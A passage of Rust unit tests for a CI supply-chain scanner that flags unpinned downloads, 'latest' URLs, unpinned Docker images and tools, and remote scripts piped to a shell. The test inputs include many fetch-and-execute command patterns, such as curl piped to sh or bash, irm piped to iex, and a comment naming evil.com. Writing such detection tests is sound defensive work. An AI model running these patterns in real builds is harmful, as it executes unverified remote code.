                "workflow.yml",
                1,
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert_eq!(c.findings.len(), 1, "verification: {verification}");
        }

        let mut c = AuditCollector::new(false);
        let mut state = ShellScanState::default();
        scan_shell_content_with_state(
            "curl -o key.asc https://example.com/v1.2.3/key.asc\ncommand gpg --import key.asc",
            "workflow.yml",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );
        scan_shell_content_with_state(
            "curl -o tool https://example.com/tool\ngpg --verify trusted.sig tool",
            "workflow.yml",
            3,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn absolute_directory_change_recovers_static_path_binding() {
        let digest = "a".repeat(64);
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            &format!(
                "cd \"$RUNNER_TEMP\"\ncd /tmp\ncurl -o tool https://example.com/tool\necho '{digest}  tool' | sha256sum -c -"
            ),
            "workflow.yml",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );

        assert!(c.findings.is_empty());
    }

    #[test]
    fn scan_shell_content_flags_parallel_pipe_to_shell() {
        let yaml = r#"
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - parallel:
          - run: curl https://example.com/install.sh | sh
"#;
        let blocks = extract_run_blocks(Path::new("workflow.yml"), yaml).unwrap();
        let mut c = AuditCollector::new(false);

        for (line, run) in blocks {
            scan_shell_content(&run, "workflow.yml", line, "", &mut c, &DEFAULT_CONFIG);
        }

        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
    }

    #[test]
    fn parallel_control_steps_do_not_create_spurious_findings() {
        let yaml = r#"
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - wait: server
      - parallel:
          - wait: server
          - cancel: server
          - uses: actions/checkout@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
          - run: echo safe
      - cancel: server
"#;
        let blocks = extract_run_blocks(Path::new("workflow.yml"), yaml).unwrap();
        let mut c = AuditCollector::new(false);

        for (line, run) in &blocks {
            scan_shell_content(run, "workflow.yml", *line, "", &mut c, &DEFAULT_CONFIG);
        }

        assert_eq!(blocks.len(), 1);
        assert_eq!(blocks[0].1.trim(), "echo safe");
        assert!(c.findings.is_empty());
    }

    #[test]
    fn scan_content_finds_uses_inside_parallel_group() {
        let yaml = r#"
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - parallel:
          - uses: actions/checkout@v4
"#;
        let refs = workflow::scan_content(yaml);

        assert_eq!(refs.len(), 1);
        assert_eq!(refs[0].full_name(), "actions/checkout");
    }

    #[test]
    fn extract_run_blocks_recurses_into_nested_parallel() {
        // `parallel:` nested inside `parallel:` — each level is a sequence of
        // steps, walked the same way as the top-level list.
        let yaml = r#"
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - parallel:
          - run: echo outer
          - parallel:
              - run: echo inner
"#;
        let blocks = extract_run_blocks(Path::new("workflow.yml"), yaml).unwrap();
        let runs = blocks.iter().map(|(_, run)| run.trim()).collect::<Vec<_>>();

        assert_eq!(runs, vec!["echo outer", "echo inner"]);
    }

    #[test]
    fn extract_run_blocks_flags_backgrounded_service_run() {
        // A `background: true` step keeps its `run:`, so a risky service start
        // must still be scanned.
        let yaml = r#"
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - name: Start service
        run: curl https://example.com/install.sh | sh
        background: true
"#;
        let blocks = extract_run_blocks(Path::new("workflow.yml"), yaml).unwrap();
        let mut c = AuditCollector::new(false);

        for (line, run) in blocks {
            scan_shell_content(&run, "workflow.yml", line, "", &mut c, &DEFAULT_CONFIG);
        }

        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
    }

    #[test]
    fn shell_scan_catches_pipe_to_shell_across_continuation() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -fsSL https://example.com/install.sh \\\n  | sh\n",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert_eq!(c.findings[0].line, Some(1));
    }

    #[test]
    fn shell_scan_catches_pipe_to_shell_after_pipeline_newline() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -fsSL https://example.com/releases/download/v1.2.3/install.sh |\n  bash\n",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("piped to shell"));
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_records_one_finding_when_multiple_url_patterns_match() {
        // curl and wget on one line reach the same line-level URL verdict;
        // two findings for the same line would be duplicate noise.
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -O https://example.com/a.tar.gz && wget https://example.com/b.tar.gz\n",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].line, Some(1));
    }

    #[test]
    fn shell_scan_docker_pull_latest_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "docker pull alpine:latest",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert_eq!(c.findings[0].category, "docker_unpinned");
        assert!(c.findings[0].description.contains("alpine:latest"));
    }

    #[test]
    fn shell_scan_docker_run_untagged_skips_options() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "sudo docker run --rm -v /tmp:/tmp -e FOO=bar alpine echo hi",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].category, "docker_unpinned");
        assert!(c.findings[0].description.contains("alpine"));
    }

    #[test]
    fn shell_scan_docker_run_versioned_or_digest_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "docker run alpine:3.20\ndocker pull ghcr.io/org/app@sha256:aaaaaaaa",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_docker_run_variable_images_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            r#"docker run $MY_IMAGE echo hi
docker run "${{ matrix.image }}" echo hi"#,
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_docker_build_and_compose_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "docker build .\ndocker compose up",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_deno_url_is_finding_when_unversioned() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "deno run --allow-net https://deno.land/x/install/mod.ts",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("deno"));
    }

    #[test]
    fn shell_scan_deno_versioned_url_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "deno run https://deno.land/x/tool@v1.2.3/mod.ts",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "versioned URL");
    }

    #[test]
    fn shell_scan_powershell_bits_and_downloadfile_are_findings() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "Start-BitsTransfer -Source https://example.com/tool.ps1 -Destination tool.ps1\n(New-Object Net.WebClient).DownloadFile('https://example.com/tool.exe', 'tool.exe')",
            "test.ps1",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 2);
        assert!(
            c.findings
                .iter()
                .any(|f| f.description.contains("Start-BitsTransfer"))
        );
        assert!(
            c.findings
                .iter()
                .any(|f| f.description.contains("WebClient.DownloadFile"))
        );
    }

    #[test]
    fn shell_scan_non_literal_fetch_to_executable_is_low_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            r#"curl -fsSL "$RELEASE_URL" -o tool"#,
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "low");
        assert!(c.findings[0].description.contains("non-literal source"));
    }

    #[test]
    fn shell_scan_non_literal_fetch_to_data_file_is_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            r#"curl -fsSL "$SCHEMA_URL" -o schema.json"#,
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.extra_data_format_allowed, 0);
    }

    #[test]
    fn shell_scan_non_literal_fetch_to_dev_null_or_later_pipe_redirect_is_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            r#"curl -fsSL "$RELEASE_URL" -o /dev/null
curl -fsSL "$RELEASE_URL" | cat > tool"#,
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_pipx_and_uv_tool_unversioned_are_findings() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "pipx install poetry\nuv tool install ruff",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 2);
        assert!(
            c.findings
                .iter()
                .any(|f| f.description.contains("pipx install"))
        );
        assert!(
            c.findings
                .iter()
                .any(|f| f.description.contains("uv tool install"))
        );
    }

    #[test]
    fn shell_scan_pipx_and_uv_tool_version_pinned_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "pipx install poetry==1.8.3\nuv tool install ruff==0.8.0",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_uvx_unversioned_is_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "uvx ruff check .",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "medium");
        assert!(c.findings[0].description.contains("uvx"));
    }

    #[test]
    fn shell_scan_uvx_version_pinned_clean() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "uvx ruff@0.8.0 check .",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_skips_comment_line_with_cargo_install() {
        // A comment documenting what a sed command matches shouldn't fire —
        // the shell never executes comment-line content.
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "# Match `cargo install TOOL --locked`",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_skips_comment_line_with_curl_pipe_to_shell() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "# Example of a bad pattern: curl https://evil.com/install.sh | sh",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_scan_unversioned_curl_is_finding() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -L https://example.com/install.sh -o foo",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn shell_scan_latest_curl_emits_single_high_finding() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -L https://example.com/releases/latest/install.sh -o foo",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
        assert!(c.findings[0].description.contains("'latest' URL"));
    }

    #[test]
    fn shell_scan_latest_wget_emits_single_high_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "wget https://example.com/releases/latest/tool.tar.gz",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
    }

    #[test]
    fn shell_scan_latest_iwr_emits_single_high_finding() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            r#"Invoke-WebRequest "https://example.com/releases/latest/tool""#,
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert_eq!(c.findings[0].severity, "high");
    }

    #[test]
    fn shell_scan_versioned_curl_is_allowed_in_verbose() {
        let mut c = AuditCollector::new(true);
        scan_shell_content(
            "curl -L https://example.com/releases/v1.2.3/foo.tar.gz -o foo",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
        assert_eq!(c.allowed[0].reason, "versioned URL");
    }

    #[test]
    fn shell_scan_versioned_curl_drops_allowed_when_not_verbose() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -L https://example.com/releases/v1.2.3/foo.tar.gz -o foo",
            "test.sh",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn js_scan_versioned_fetch_is_allowed() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            r#"const r = await fetch("https://example.com/api/1.2.3/data");"#,
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());
        assert_eq!(c.allowed.len(), 1);
    }

    #[test]
    fn js_scan_unversioned_fetch_is_finding() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            r#"const r = await fetch("https://example.com/api/data");"#,
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn js_scan_follows_bounded_literal_aliases() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            "const endpoint = `https://example.com/install.sh`;\nconst target = endpoint;\nfetch(target);",
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(
            c.findings[0]
                .description
                .contains("bound to an external URL")
        );
    }

    #[test]
    fn js_scan_invalidates_literal_binding_after_dynamic_reassignment() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            "let endpoint = 'https://example.com/v1.2.3/tool';\nendpoint = process.env.DOWNLOAD_URL;\nfetch(endpoint);",
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
        assert!(c.findings[0].description.contains("could not be verified"));
    }

    #[test]
    fn js_scan_invalidates_literal_binding_after_concatenation() {
        let mut c = AuditCollector::new(true);
        scan_js_content(
            "let endpoint = 'https://example.com/v1.2.3/tool';\nendpoint = endpoint + '/../latest/tool';\nfetch(endpoint);",
            "test.js",
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
        assert!(c.allowed.is_empty());
        assert!(c.findings[0].description.contains("could not be verified"));
    }

    #[test]
    fn js_scan_invalidates_literal_binding_after_compound_assignment() {
        for operator in ["+=", "??=", "&&=", "||=", "**=", "<<=", ">>=", ">>>="] {
            let mut c = AuditCollector::new(true);
            scan_js_content(
                &format!(
                    "let endpoint = 'https://example.com/v1.2.3/tool';\nendpoint {operator} '/../latest/tool';\nfetch(endpoint);"
                ),
                "test.js",
                "",
                &mut c,
                &DEFAULT_CONFIG,
            );
            assert_eq!(c.findings.len(), 1, "operator: {operator}");
            assert!(c.allowed.is_empty(), "operator: {operator}");
            assert!(
                c.findings[0].description.contains("could not be verified"),
                "operator: {operator}"
            );
        }
    }

    #[test]
    fn js_scan_does_not_treat_comparison_or_arrow_as_assignment() {
        let mut bindings = HashMap::from([(
            "endpoint".to_string(),
            "https://example.com/v1.2.3/tool".to_string(),
        )]);
        update_literal_url_binding("endpoint === candidate", &mut bindings);
        update_literal_url_binding("endpoint => endpoint", &mut bindings);
        assert_eq!(
            bindings.get("endpoint").map(String::as_str),
            Some("https://example.com/v1.2.3/tool")
        );
    }

    #[test]
    fn reviewed_fetch_execution_forms_keep_pipe_precedence() {
        for line in [
            "curl https://example.com/v1.2.3/tool | sudo -E bash -",
            "curl https://example.com/v1.2.3/tool | /usr/bin/env bash",
            "irm https://example.com/v1.2.3/tool | iex",
            "python3 -c \"$(curl https://example.com/v1.2.3/tool)\"",
            "node -e \"$(curl https://example.com/v1.2.3/tool)\"",
            "node --eval \"$(curl https://example.com/v1.2.3/tool)\"",
            "ruby -e \"$(curl https://example.com/v1.2.3/tool)\"",
            ". <(curl https://example.com/v1.2.3/tool)",
            "bash <<< \"$(curl https://example.com/v1.2.3/tool)\"",
            "curl https://example.com/v1.2.3/tool |& bash",
        ] {
            let mut collector = AuditCollector::new(true);
            scan_shell_content(line, "test.sh", 1, "", &mut collector, &DEFAULT_CONFIG);
            assert_eq!(collector.findings.len(), 1, "{line}");
            assert_eq!(collector.findings[0].severity, "high", "{line}");
            assert_eq!(
                collector.findings[0].finding_kind,
                Some(audit_patterns::FindingKind::PipeToShell),
                "{line}"
            );
        }
        let mut collector = AuditCollector::new(false);
        scan_dockerfile_content(
            "FROM scratch\nRUN curl \\\n# ignored by Docker\n https://example.com/v1.2.3/tool | sudo -E bash\n",
            "Dockerfile",
            "",
            &mut collector,
            &DEFAULT_CONFIG,
        );
        assert_eq!(collector.findings.len(), 1);
        assert_eq!(collector.findings[0].severity, "high");
    }

    #[test]
    fn url_and_command_exemptions_cannot_cover_other_fetches() {
        let sha = "a".repeat(40);
        for line in [
            "curl HTTPS://example.com/tool -o tool".to_string(),
            "curl example.com/tool -o tool".to_string(),
            "wget -O tool example.com/tool".to_string(),
            "curl -o tool https://example.com/tool | jq .".to_string(),
            "curl https://example.com/tool | tee tool | jq .".to_string(),
            "curl https://example.com/tool | jq -n .".to_string(),
            "curl https://example.com/tool | jq . input.json".to_string(),
            "curl https://example.com/v1.2.3/../tool -o tool".to_string(),
            "curl https://example.com/v1.2.3/%2e%2e/tool -o tool".to_string(),
            "curl https://example.com/tool -o tool; echo 'https://example.com/tool' | jq ."
                .to_string(),
            "curl https://example.com/tool -o tool; curl https://example.com/tool.json | jq ."
                .to_string(),
            "git clone --branch v1.2.3 https://example.com/a && git clone https://example.com/b"
                .to_string(),
            format!("git clone https://example.com/a\ngit -C a checkout {sha} -- file"),
        ] {
            let mut collector = AuditCollector::new(true);
            scan_shell_content(&line, "test.sh", 1, "", &mut collector, &DEFAULT_CONFIG);
            assert_eq!(collector.findings.len(), 1, "{line}");
        }
        for line in [
            "curl HTTPS://example.com/v1.2.3/tool -o tool",
            "curl example.com/v1.2.3/tool -o tool",
            "curl example.com/data | jq .",
            "curl https://example.com/data | jq -r --arg key value .key",
            "DATA=$(curl https://example.com/data | jq -r .key)",
            "curl -o tool.sh https://example.com/v1.2.3/tool",
        ] {
            let mut collector = AuditCollector::new(true);
            scan_shell_content(line, "test.sh", 1, "", &mut collector, &DEFAULT_CONFIG);
            assert!(collector.findings.is_empty(), "{line}");
        }
    }

    #[test]
    fn verification_must_follow_the_same_download_generation() {
        let digest = "a".repeat(64);
        for script in [
            format!(
                "echo '{digest} tool' | sha256sum -c - && curl -o tool https://example.com/tool"
            ),
            format!(
                "curl -o tool https://example.com/v1.2.3/tool\necho '{digest} tool' | sha256sum -c - && curl -o tool https://example.com/tool"
            ),
        ] {
            let mut collector = AuditCollector::new(true);
            scan_shell_content(&script, "test.sh", 1, "", &mut collector, &DEFAULT_CONFIG);
            assert_eq!(collector.findings.len(), 1, "{script}");
        }
        for latest in [
            "'https://example.com/latest'",
            "\"https://example.com/latest?format=json\"",
            "https://example.com/latest/data.json",
        ] {
            let script = format!("curl -o tool {latest}\necho '{digest} tool' | sha256sum -c -");
            let mut collector = AuditCollector::new(true);
            scan_shell_content(&script, "test.sh", 1, "", &mut collector, &DEFAULT_CONFIG);
            assert_eq!(collector.findings.len(), 1, "{script}");
            assert_eq!(collector.findings[0].severity, "high", "{script}");
        }
    }

    #[test]
    fn downloaded_or_network_verification_material_never_suppresses() {
        for (setup, verification) in [
            (
                "",
                "cosign verify-blob --key https://example.com/v1.2.3/key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.pem https://example.com/v1.2.3/key.pem\n",
                "cosign verify-blob --key=key.pem --signature trusted.sig tool",
            ),
            (
                "curl https://example.com/v1.2.3/key.pem | tee key.pem\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.raw https://example.com/v1.2.3/key.pem\ncat key.raw > key.pem\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o keys.tar https://example.com/v1.2.3/keys.tar\ntar -xf keys.tar\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.pub https://example.com/v1.2.3/key.pub\n",
                "minisign -V -m tool -pkey.pub -xtrusted.sig",
            ),
            (
                "curl https://example.com/v1.2.3/key.pem | dd of=key.pem\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.raw https://example.com/v1.2.3/key.pem\ndd if=key.raw of=key.pem\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "gpg --recv-keys 12345678\n",
                "gpg --verify trusted.sig tool",
            ),
            (
                "gpg --fetch-keys https://example.com/key.asc\n",
                "gpg --verify trusted.sig tool",
            ),
            (
                "",
                "cosign verify-blob --key tool --signature trusted.sig different-file",
            ),
            (
                "curl -o key.raw https://example.com/v1.2.3/key.pem\ncat <key.raw > key.pem\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.raw https://example.com/v1.2.3/key.pem\ntee key.pem <key.raw\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.raw https://example.com/v1.2.3/key.pem\ntee key.pem < key.raw\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o keys.tar https://example.com/v1.2.3/keys.tar\ntar -xfkeys.tar\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o keys.tar https://example.com/v1.2.3/keys.tar\ntar --extract --file=keys.tar\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o keys.tar https://example.com/v1.2.3/keys.tar\ntar -x <keys.tar\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.raw https://example.com/v1.2.3/key.pem\ncat 0<key.raw > key.pem\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.raw https://example.com/v1.2.3/key.pem\ndd 0<key.raw of=key.pem\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.raw https://example.com/v1.2.3/key.pem\ntee key.pem 0<key.raw\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o keys.tar https://example.com/v1.2.3/keys.tar\ntar -xf - 0<keys.tar\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o keys.tar https://example.com/v1.2.3/keys.tar\ntar --extr -f keys.tar\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o keys.tar https://example.com/v1.2.3/keys.tar\ntar -x --fil=keys.tar\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o keys.tar https://example.com/v1.2.3/keys.tar\ntar fx keys.tar\n",
                "cosign verify-blob --key key.pem --signature trusted.sig tool",
            ),
            (
                "curl -o key.pub https://example.com/v1.2.3/key.pub\ngpg --import <key.pub\n",
                "gpg --verify trusted.sig tool",
            ),
            (
                "curl -o key.pub https://example.com/v1.2.3/key.pub\ncat key.pub | gpg --import\n",
                "gpg --verify trusted.sig tool",
            ),
        ] {
            let script = format!("{setup}curl -o tool https://example.com/tool\n{verification}");
            let mut collector = AuditCollector::new(true);
            scan_shell_content(&script, "test.sh", 1, "", &mut collector, &DEFAULT_CONFIG);
            assert_eq!(collector.findings.len(), 1, "{script}");
        }
        let script = format!(
            "gpg --recv-keys 12345678\ncurl -o tool https://example.com/tool\necho '{} tool' | sha256sum -c -",
            "a".repeat(64)
        );
        let mut collector = AuditCollector::new(true);
        scan_shell_content(&script, "test.sh", 1, "", &mut collector, &DEFAULT_CONFIG);
        assert!(collector.findings.is_empty());
    }

    #[test]
    fn language_run_steps_preserve_runtime_material_taint() {
        for verbose in [false, true] {
            for (shell, content) in [
                (
                    "python",
                    "import urllib.request\nopen('key.pem', 'wb').write(urllib.request.urlopen('https://example.com/v1.2.3/key.pem').read())",
                ),
                (
                    "node",
                    "fetch('https://example.com/v1.2.3/key.pem').then(r => r.text()).then(key => require('fs').writeFileSync('key.pem', key));",
                ),
            ] {
                let mut collector = AuditCollector::new(verbose);
                let mut state = ShellScanState::default();
                for (shell, content) in [
                    (shell, content),
                    (
                        "bash",
                        "curl -o tool https://example.com/tool\ncosign verify-blob --key key.pem --signature trusted.sig tool",
                    ),
                ] {
                    assert!(scan_run_block(
                        &WorkflowRunBlock {
                            line: 1,
                            content: content.to_string(),
                            working_directory: None,
                            shell: Some(shell.to_string())
                        },
                        "test.yml",
                        "",
                        &mut collector,
                        &DEFAULT_CONFIG,
                        &mut state
                    ));
                }
                assert_eq!(collector.findings.len(), 1, "{shell}, verbose={verbose}");
            }
        }
        let mut collector = AuditCollector::new(false);
        let mut state = ShellScanState::default();
        let block = WorkflowRunBlock {
            line: 1,
            content: "print('hello')".to_string(),
            working_directory: None,
            shell: Some("python".to_string()),
        };
        assert!(scan_run_block(
            &block,
            "test.yml",
            "",
            &mut collector,
            &DEFAULT_CONFIG,
            &mut state
        ));
        assert!(state.runtime_downloads.is_empty());
    }

    #[test]
    fn chained_bindings_preserve_inner_invalidation_and_comparison_boundaries() {
        let url = "https://example.com/v1.2.3/tool";
        for (line, remaining) in [
            ("first = second = dynamic", vec![]),
            ("first = second == candidate", vec!["second"]),
            ("first = second => candidate", vec!["second"]),
            ("first += second", vec!["second"]),
        ] {
            let mut bindings = HashMap::from([
                ("first".to_string(), url.to_string()),
                ("second".to_string(), url.to_string()),
            ]);
            update_literal_url_binding(line, &mut bindings);
            assert_eq!(bindings.len(), remaining.len(), "{line}");
            for name in remaining {
                assert_eq!(bindings.get(name).map(String::as_str), Some(url), "{line}");
            }
        }
    }

    #[test]
    fn javascript_quote_index_preserves_prefix_semantics() {
        let alphabet = ['a', '\'', '"', '`', '\\', '$', '{', '}', 'é'];
        for number in 0..alphabet.len().pow(5) {
            let mut encoded = number;
            let mut line = String::new();
            for _ in 0..5 {
                line.push(alphabet[encoded % alphabet.len()]);
                encoded /= alphabet.len();
            }
            assert_quote_prefixes(&line);
        }
        for line in [
            "`text ${fetch(endpoint)} more`",
            "`outer ${`inner ${fn({key: 'value'})}`} tail`",
            "'escaped \\\' quote' + \"é\"",
            "`escaped \\${quoted} ${call()} $",
        ] {
            assert_quote_prefixes(line);
        }
    }

    #[test]
    fn javascript_delimiter_index_preserves_subslice_splitting() {
        let alphabet = [
            'a', '\'', '"', '`', '\\', '(', ')', '[', ']', '{', '}', ',', '=', ':',
        ];
        for mut encoded in 0..alphabet.len().pow(4) {
            let mut source = String::new();
            for _ in 0..4 {
                source.push(alphabet[encoded % alphabet.len()]);
                encoded /= alphabet.len();
            }
            let index = JavaScriptDelimiterIndex::new(&source);
            for start in 0..=source.len() {
                for end in start..=source.len() {
                    let value = &source[start..end];
                    for needle in [',', '=', ':'] {
                        assert_eq!(
                            index.split_once(value, needle),
                            top_level_split_once(value, needle),
                            "{source:?}: {start}..{end}, {needle}"
                        );
                    }
                    assert_eq!(index.comma_segments(value), top_level_comma_segments(value));
                }
            }
        }
    }

    #[test]
    fn deeply_nested_binding_patterns_preserve_parameter_names() {
        let pattern = format!("{}endpoint{}", "[{value:".repeat(5000), "}]".repeat(5000));
        assert_eq!(
            javascript_bound_parameter_names(&pattern),
            HashSet::from(["endpoint".to_string()])
        );
        assert_eq!(
            javascript_bound_parameter_names(
                "{url: endpoint = fallback, ...rest}, [first, second]"
            ),
            HashSet::from(["endpoint", "rest", "first", "second"].map(str::to_string))
        );
    }

    fn assert_quote_prefixes(line: &str) {
        let positions: Vec<usize> = line
            .char_indices()
            .map(|(index, _)| index)
            .chain([line.len()])
            .collect();
        let forward = JavaScriptQuoteIndex::new(line);
        let backward = JavaScriptQuoteIndex::new(line);
        for &position in &positions {
            assert_eq!(
                forward.is_quoted(position),
                javascript_position_is_quoted(line, position),
                "{line:?} at {position}"
            );
        }
        for &position in positions.iter().rev() {
            assert_eq!(
                backward.is_quoted(position),
                javascript_position_is_quoted(line, position),
                "{line:?} at {position} queried after later positions"
            );
        }
    }

    #[test]
    fn latest_url_fetch_is_reported_once_per_line() {
        let url = "https://example.com/releases/latest/download/tool";
        let mut js = AuditCollector::new(false);
        scan_js_content(
            &format!("fetch(\"{url}\");\n"),
